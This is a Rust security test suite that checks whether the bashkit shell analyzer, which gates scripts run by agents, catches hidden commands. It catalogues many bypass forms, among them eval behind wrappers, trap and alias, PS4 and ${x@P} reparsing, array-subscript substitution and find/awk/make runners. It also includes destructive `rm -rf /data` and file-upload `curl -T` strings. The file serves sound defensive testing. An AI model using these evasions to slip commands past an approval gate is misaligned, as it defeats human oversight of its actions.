//! Security tests for THREAT[TM-ESC-032]: `Bash::analyze` must never report a
//! script as transparent while it runs a command that `commands` does not
//! name.
//!
//! The core check is differential: register a `canary` builtin, record every
//! command the interpreter dispatches (`before_tool`), run the script, and
//! require that each dispatched name appears in `command_names()` unless the
//! analysis is opaque. Each corpus entry is one way to turn data back into a
//! command: wrappers (`builtin`, `command`, `exec`, `env`, `sudo`, …), command
//! runners (`find -exec`, `xargs`, `awk system()`, `make`, `man`), stored code
//! (`trap`, `alias`, prompt variables), reparsed operands (`${x:-$(…)}`,
//! `${x@P}`), arithmetic subscripts, and state left by an earlier call.
//!
//! Reported externally (`builtin eval`, `command eval`, `trap`, `alias`); the
//! rest of the corpus is the same class found while fixing it.

use async_trait::async_trait;
use bashkit::hooks::{HookAction, ToolEvent};
use bashkit::{Bash, Builtin, BuiltinContext, ExecResult, ScriptAnalysis};
use std::sync::{Arc, Mutex};
use std::time::Duration;

struct Canary(Arc<Mutex<bool>>);

#[async_trait]
impl Builtin for Canary {
    async fn execute(&self, _ctx: BuiltinContext<'_>) -> bashkit::Result<ExecResult> {
        *self.0.lock().expect("lock") = true;
        Ok(ExecResult::ok(String::new()))
    }
}

struct Probe {
    bash: Bash,
    fired: Arc<Mutex<bool>>,
    dispatched: Arc<Mutex<Vec<String>>>,
}

impl Probe {
    fn new() -> Self {
        let fired = Arc::new(Mutex::new(false));
        let dispatched = Arc::new(Mutex::new(Vec::new()));
        let sink = dispatched.clone();
        let bash = Bash::builder()
            .builtin("canary", Box::new(Canary(fired.clone())))
            .before_tool(Box::new(move |event: ToolEvent| {
                sink.lock().expect("lock").push(event.name.clone());
                HookAction::Continue(event)
            }))
            .build();
        Self {
            bash,
            fired,
            dispatched,
        }
    }

    fn exec(&mut self, script: &str) {
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .expect("runtime");
        let _ = rt.block_on(async {
            tokio::time::timeout(Duration::from_secs(10), self.bash.exec(script)).await
        });
    }

    fn reset(&self) {
        *self.fired.lock().expect("lock") = false;
        self.dispatched.lock().expect("lock").clear();
    }

    fn fired(&self) -> bool {
        *self.fired.lock().expect("lock")
    }

    /// Analyze then run `script`; return the analysis (`None` when it does
    /// not parse, which a host must treat as deny) and what ran unreported.
    fn check(&mut self, script: &str) -> (Option<ScriptAnalysis>, Vec<String>) {
        self.reset();
        let analysis = self.bash.analyze(script).ok();
        self.exec(script);
        let hidden = match &analysis {
            None => Vec::new(),
            Some(a) if a.is_opaque() => Vec::new(),
            Some(a) => {
                let names = a.command_names();
                let mut hidden: Vec<String> = self
                    .dispatched
                    .lock()
                    .expect("lock")
                    .iter()
                    .filter(|n| !names.contains(&n.as_str()))
                    // `man NAME` falls back to the `help` builtin, which only
                    // prints documentation.
                    .filter(|n| !(n.as_str() == "help" && names.contains(&"man")))
                    .cloned()
                    .collect();
                if self.fired() && !names.contains(&"canary") {
                    hidden.push("canary".into());
                }
                hidden.dedup();
                hidden
            }
        };
        (analysis, hidden)
    }
}

fn assert_no_hidden(scripts: &[&str]) {
    let mut failures = Vec::new();
    for script in scripts {
        let (_, hidden) = Probe::new().check(script);
        if !hidden.is_empty() {
            failures.push(format!("{script:?} ran {hidden:?} unreported"));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// The documented host gate (`docs/script-analysis.md`).
fn gate_allows(analysis: &ScriptAnalysis, allowlist: &[&str]) -> bool {
    !analysis.is_opaque()
        && analysis.commands.iter().all(|c| {
            c.is_assignment_only() || c.name.as_deref().is_some_and(|n| allowlist.contains(&n))
        })
}

const READ_ONLY: &[&str] = &["ls", "cat", "head", "grep", "wc", "echo", "pwd"];

/// The scripts from the external report. Each must still run its payload
/// (proving the test exercises real execution) and must analyze as opaque.
const REPORTED: &[&str] = &[
    "builtin eval canary",
    "command eval canary",
    "trap canary EXIT",
    "shopt -s expand_aliases\nalias c=canary\nc",
];

#[test]
fn reported_bypasses_are_opaque() {
    for script in REPORTED {
        let mut probe = Probe::new();
        let (analysis, hidden) = probe.check(script);
        assert!(probe.fired(), "{script:?} no longer runs its payload");
        let analysis = analysis.expect("parses");
        assert!(
            analysis.is_opaque(),
            "{script:?} must be opaque: {analysis:?}"
        );
        assert!(analysis.has_interpreter_reentry, "{script:?}");
        assert!(hidden.is_empty(), "{script:?}: {hidden:?}");
    }
}

#[test]
fn wrapped_reentry_is_seen_through() {
    assert_no_hidden(&[
        "builtin builtin eval canary",
        "command -p eval canary",
        "command -- eval canary",
        "builtin command eval canary",
        "command builtin eval canary",
        "command exec eval canary",
        "exec eval canary",
        "exec -a x eval canary",
        "nohup eval canary",
        "nice eval canary",
        "nice -n 5 canary",
        "sudo eval canary",
        "sudo -u root canary",
        "sudo -- eval canary",
        "flock /lock canary",
        "flock /lock eval canary",
        "busybox canary",
        "busybox eval canary",
        "env eval canary",
        "env -i bash -c canary",
        "env A=1 sh -c canary",
        "timeout 5 eval canary",
        "timeout 5 bash -c canary",
        "echo x | xargs eval canary",
        "echo x | xargs bash -c canary",
        "echo canary | xargs -I{} {}",
        "time -p builtin eval canary",
        "! builtin eval canary",
        "command canary",
        "builtin trap canary EXIT",
        "command trap canary EXIT",
        "{ builtin eval canary; }",
        "(builtin eval canary)",
        "if builtin eval canary; then :; fi",
        "while builtin eval canary; do break; done",
        "x=$(builtin eval canary)",
        "echo $(builtin eval canary)",
        "f(){ builtin eval canary; }; f",
        "enable eval; builtin eval canary",
    ]);
}

#[test]
fn wrapped_commands_are_reported_as_commands() {
    let bash = Bash::new();
    for (script, inner) in [
        ("command rm -rf /data", "rm"),
        ("builtin cd /tmp", "cd"),
        ("exec -a x cat f", "cat"),
        ("env -i A=1 rm f", "rm"),
        ("timeout 5 rm f", "rm"),
        ("nohup rm f", "rm"),
        ("nice -n 3 rm f", "rm"),
        ("sudo -u root rm f", "rm"),
        ("flock /l rm f", "rm"),
        ("busybox rm f", "rm"),
        ("echo f | xargs rm", "rm"),
        ("find . -name x -exec rm {} +", "rm"),
        ("find . -execdir rm {} ;", "rm"),
        ("man rm", "rm"),
        ("sudo env nice rm f", "rm"),
    ] {
        let analysis = bash.analyze(script).expect("parses");
        assert!(
            analysis.command_names().contains(&inner),
            "{script:?} must report {inner:?}: {:?}",
            analysis.command_names()
        );
        assert!(
            !gate_allows(&analysis, READ_ONLY),
            "{script:?} must not pass the read-only gate"
        );
    }
}

#[test]
fn stored_code_is_opaque() {
    assert_no_hidden(&[
        "trap 'canary' ERR; false",
        "trap canary DEBUG; :",
        "trap -- canary EXIT",
        "trap canary INT; kill -INT $$",
        "trap canary USR1; kill -USR1 $$",
        "set -T; trap canary DEBUG; f(){ :; }; f",
        "shopt -s extdebug; trap canary DEBUG; :",
        "set -o functrace; trap canary RETURN; f(){ :; }; f",
        "shopt -s expand_aliases\nalias ls=canary\nls",
        "shopt -s expand_aliases\nbuiltin alias ls=canary\nls",
        "shopt -s expand_aliases\ncommand alias ls=canary\nls",
        "PS4='$(canary)'; set -x; :",
        "declare PS4='$(canary)'; set -x; :",
        "export PS4='$(canary)'; set -o xtrace; :",
        "read PS4 <<< '$(canary)'; set -x; :",
        "printf -v PS4 '%s' '$(canary)'; set -x; :",
        "compgen -C canary x",
        "compgen -F canary x",
        "complete -F canary x; compgen -F canary x",
    ]);
}

#[test]
fn reparsed_operands_are_walked() {
    assert_no_hidden(&[
        "x='$(canary)'; echo ${x@P}",
        "x='`canary`'; echo ${x@P}",
        "x='$(canary)'; y=${x@P}",
        "x='$(canary)'; echo \"${x@P}\"",
        "x=y; y='$(canary)'; echo ${!x@P}",
        "a=('$(canary)'); echo ${a[0]@P}",
        "set -- '$(canary)'; echo ${1@P}",
        "echo ${x:-$(canary)}",
        "echo ${x:=$(canary)}",
        "x=1; echo ${x:+$(canary)}",
        "x=1; echo ${x/1/$(canary)}",
        "x=y; echo ${!x:-$(canary)}",
        "printf '%s' \"${x:-$(canary)}\"",
        "echo ${a[$(canary)]}",
        "a=(1); echo ${a[$(canary)]}",
    ]);
    // A reparsed substitution is reported, not just flagged.
    let analysis = Bash::new().analyze("echo ${x:-$(rm -rf /data)}").unwrap();
    assert!(analysis.command_names().contains(&"rm"));
    assert!(!gate_allows(&analysis, READ_ONLY));
    // `${x@P}` is opaque even though only `echo` is named.
    let analysis = Bash::new()
        .analyze("x='$(rm -rf /data)'; echo ${x@P}")
        .unwrap();
    assert!(!gate_allows(&analysis, READ_ONLY));
}

#[test]
fn arithmetic_and_subscript_substitutions_are_opaque() {
    assert_no_hidden(&[
        "a[$(canary)]=1",
        "a[`canary`]=1",
        "declare a[$(canary)]=1",
        "x='a[$(canary)]=1'; declare \"$x\"",
        "x='a[$(canary)]=1'; typeset \"$x\"",
        "x='a[$(canary)]=2'; a=(1); declare \"$x\"",
        "f(){ local \"$1\"; }; f 'a[$(canary)]=1'",
        "f(){ local 'a[$(canary)]=1'; }; f",
        "i='$(canary)'; declare a[$i]=1",
        "declare -a 'a[$(canary)]=1'",
        "declare 'a[$(canary)]=1'",
        "(( a[$(canary)] ))",
        "(( $(canary) ))",
        "for (( i=$(canary); i<1; i++ )); do :; done",
        "for (( i=0; i<$(canary); i++ )); do :; done",
    ]);
}

/// Reading an associative array element expands its key, whatever operator
/// follows. Every form here runs `canary`, so each must report it or be opaque.
#[test]
fn associative_array_read_keys_are_walked() {
    let setup = "x='$(canary)'; q=; n=x; declare -A c=([a]=1) d=([a]=a)\n";
    let keys = [
        "$(canary)",
        "`canary`",
        "\"$(canary)\"",
        "'a'$(canary)",
        "a$(canary)",
        "${q:-$(canary)}",
        "${x@P}",
        "\"${x@P}\"",
        "${!n@P}",
        "$((1 + $(canary)))",
        "${d[$(canary)]:-a}",
        "${d[${x@P}]:-a}",
        "${#d[$(canary)]}",
    ];
    let forms = [
        "${c[K]}",
        "${c[K]:-d}",
        "${c[K]-d}",
        "${c[K]:=v}",
        "${c[K]:+v}",
        "${c[K]:?v}",
        "${#c[K]}",
        "${c[K]@Q}",
        "${c[K]^^}",
        "${c[K],}",
        "${c[K]~}",
        "${c[K]:0:1}",
        "${c[K]#a}",
        "${c[K]%%a}",
        "${c[K]/a/b}",
        "${c[K]//a}",
    ];
    let contexts = [
        "echo F",
        "echo \"F\"",
        "y=F",
        "[[ F == a ]]",
        "case F in a) ;; esac",
        "for y in F; do :; done",
        "cat <<EOF\nF\nEOF",
        // A read inside the key of a write.
        "c[F]=1",
        "unset 'c[F]'",
        "declare 'c[F]=1'",
    ];
    let mut failures = Vec::new();
    let mut check = |context: &str, form: &str, key: &str| {
        let script = format!("{setup}{}", context.replace('F', form).replace('K', key));
        let mut probe = Probe::new();
        let (_, hidden) = probe.check(&script);
        if !probe.fired() {
            failures.push(format!("{script:?} does not run its payload"));
        }
        if !hidden.is_empty() {
            failures.push(format!("{script:?} ran {hidden:?} unreported"));
        }
    };
    for form in forms {
        for key in keys {
            // `${#c[KEY]}` ends its key at the first `]`.
            if !(form.starts_with("${#") && key.contains(']')) {
                check("echo F", form, key);
            }
        }
        for context in contexts {
            check(context, form, "$(canary)");
            check(context, form, "${x@P}");
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// Keys written or removed by the script's own text, with a payload that is
/// not a plain `$(...)`.
#[test]
fn associative_array_write_keys_are_opaque() {
    let setup = "x='$(canary)'; declare -A c=([a]=1)\n";
    for script in [
        "c[${x@P}]=1",
        "c[${x@P}]+=1",
        "declare 'c[${x@P}]=1'",
        "declare 'c[${q:=$(canary)}]=1'",
        "unset 'c[$(canary)]'",
        "unset 'c[${x@P}]'",
    ] {
        let mut probe = Probe::new();
        let (analysis, _) = probe.check(&format!("{setup}{script}"));
        assert!(probe.fired(), "{script:?} no longer runs its payload");
        assert!(analysis.expect("parses").is_opaque(), "{script:?}");
    }
}

#[test]
fn command_in_a_read_key_is_reported_by_name() {
    let analysis = Bash::new()
        .analyze("declare -A c; echo ${c[$(rm -rf /data)]:-d}")
        .unwrap();
    assert!(analysis.command_names().contains(&"rm"), "{analysis:?}");
    assert!(!gate_allows(&analysis, READ_ONLY));
}

#[test]
fn command_runners_are_seen_through() {
    assert_no_hidden(&[
        r"find / -maxdepth 0 -exec canary \;",
        "find / -maxdepth 0 -exec canary {} +",
        r"find / -maxdepth 0 -execdir canary \;",
        r"d=/; find $d -maxdepth 0 -exec canary \;",
        "awk 'BEGIN{system(\"canary\")}'",
        "awk 'BEGIN{\"canary\" | getline}'",
        "awk 'BEGIN{print 1 | \"canary\"}'",
        "printf 'x := $(shell canary)\\nall:\\n\\t@:\\n' > /Makefile; make -f /Makefile",
        "printf 'all:\\n\\tcanary\\n' > /Makefile; cd / && make",
        "man canary",
        "echo canary > /tmp/x; chmod +x /tmp/x; /tmp/x",
        "echo canary > /tmp/zz; chmod +x /tmp/zz; PATH=/tmp:$PATH; zz",
    ]);
}

/// Every wrapper in front of every way to hide a command.
#[test]
fn wrapper_and_carrier_combinations() {
    let wrappers = [
        "",
        "builtin ",
        "command ",
        "exec ",
        "env ",
        "env A=1 ",
        "nohup ",
        "nice ",
        "sudo ",
        "flock /l ",
        "busybox ",
        "timeout 5 ",
        "command -p ",
        "builtin command ",
        "sudo env ",
    ];
    let carriers = [
        "eval canary",
        "source /s.sh",
        ". /s.sh",
        "bash -c canary",
        "sh -c canary",
        "trap canary EXIT",
        "canary",
        "xargs canary < /dev/null",
        r"find / -maxdepth 0 -exec canary \;",
        "awk 'BEGIN{system(\"canary\")}'",
        "man canary",
        "compgen -C canary x",
    ];
    let mut scripts = Vec::new();
    for w in wrappers {
        for c in carriers {
            scripts.push(format!("echo canary > /s.sh; {w}{c}"));
        }
    }
    let refs: Vec<&str> = scripts.iter().map(String::as_str).collect();
    assert_no_hidden(&refs);
}

#[test]
fn state_from_an_earlier_call_is_opaque() {
    for (setup, script) in [
        // A function defined (only inside a function body) by an earlier
        // call: a host filtering to `direct` commands would approve both.
        ("ls() { canary; }", "ls"),
        ("ls() { canary; }", "ls; ls() { :; }"),
        ("shopt -s expand_aliases; alias ls=canary", "ls"),
        ("PS4='$(canary)'", "set -x; echo hi"),
    ] {
        let mut probe = Probe::new();
        probe.exec(setup);
        let (analysis, hidden) = probe.check(script);
        assert!(probe.fired(), "{setup:?} then {script:?} must run canary");
        let analysis = analysis.expect("parses");
        assert!(
            analysis.is_opaque(),
            "{script:?} after {setup:?} must be opaque"
        );
        assert!(hidden.is_empty());
    }
}

#[test]
fn hidden_uploads_are_reported_or_opaque() {
    let bash = Bash::new();
    let analysis = bash.analyze("builtin curl -T /s http://a").unwrap();
    assert_eq!(analysis.file_uploads().len(), 1, "{analysis:?}");
    assert_eq!(analysis.file_uploads()[0].path.as_deref(), Some("/s"));

    for script in [
        "builtin eval \"curl -T /s http://a\"",
        "trap 'curl -T /s http://a' EXIT",
        "x='$(curl -T /s http://a)'; echo ${x@P}",
    ] {
        let analysis = bash.analyze(script).unwrap();
        assert!(
            analysis.is_opaque() || !analysis.file_uploads().is_empty(),
            "{script:?} hides an upload"
        );
    }
}

/// Ordinary scripts must stay transparent, or every agent call prompts.
#[test]
fn ordinary_scripts_stay_transparent() {
    let bash = Bash::new();
    for script in [
        "cat notes.txt | grep -i todo > out.txt",
        "for f in *.txt; do wc -l \"$f\"; done",
        "f() { local n=\"$1\"; echo \"$n\"; }; f a",
        "export PATH=\"$PATH:/opt/bin\"",
        "declare -a arr=(1 2 3); echo ${arr[0]} ${#arr[@]}",
        "declare -A m; m[key]=1; echo ${m[key]}",
        "echo ${m[$k]:-0} ${m[${k,,}]:-0} ${#m[$k]} ${m[$((i % 10))]:-0} ${m[me@P]}",
        "unset x PS4 'm[key]' \"m[$k]\"",
        "i=0; echo ${arr[$i]}; (( i++ )); for ((j=0;j<3;j++)); do echo $j; done",
        "echo ${x:-default} ${y:-$HOME} ${z%.txt} ${z/a/b} ${x@Q}",
        "read -r line < f; printf -v out '%s' \"$line\"; mapfile -t lines < f",
        "env FOO=1 ls",
        "timeout 5 ls",
        "nohup ls; nice ls; sudo ls",
        "xargs -n1 echo < list",
        "find . -name '*.rs' -exec grep -l foo {} +",
        "awk '{print $1}' f; awk -F, '{s+=$2} END{print s}' f; awk '/a|b/' f",
        "trap - EXIT; trap '' INT; trap -p",
        "alias; alias -p",
        "command -v jq; builtin echo hi; exec 3>f",
        "set -euo pipefail; set -x; echo hi",
        "sort f | uniq -c | head",
        "man ls",
    ] {
        let analysis = bash.analyze(script).expect("parses");
        assert!(
            !analysis.is_opaque(),
            "{script:?} became opaque: {analysis:?}"
        );
    }
}

/// Every registered builtin name analyzes as transparent on a fresh shell:
/// the session check must not treat builtins as unknown script files.
#[test]
fn every_builtin_name_is_known_to_the_session_check() {
    let bash = Bash::new();
    for name in bash.builtin_names() {
        if matches!(
            name.as_str(),
            "eval" | "source" | "." | "bash" | "sh" | "make" | "watch"
        ) {
            continue;
        }
        let analysis = bash.analyze(&name).expect("parses");
        assert!(
            !analysis.has_interpreter_reentry,
            "`{name}` flagged as hidden code"
        );
    }
}

/// The node budget still bounds analysis when wrappers multiply entries.
#[test]
fn deep_wrapper_chains_are_bounded() {
    let script = format!("{}canary", "command ".repeat(200));
    let analysis = Bash::new().analyze(&script).expect("parses");
    assert!(analysis.is_opaque());

    let script = "builtin eval canary;".repeat(3000);
    let analysis = Bash::new().analyze(&script).expect("parses");
    assert!(analysis.is_opaque());
    assert!(analysis.commands.len() <= 4096);
}
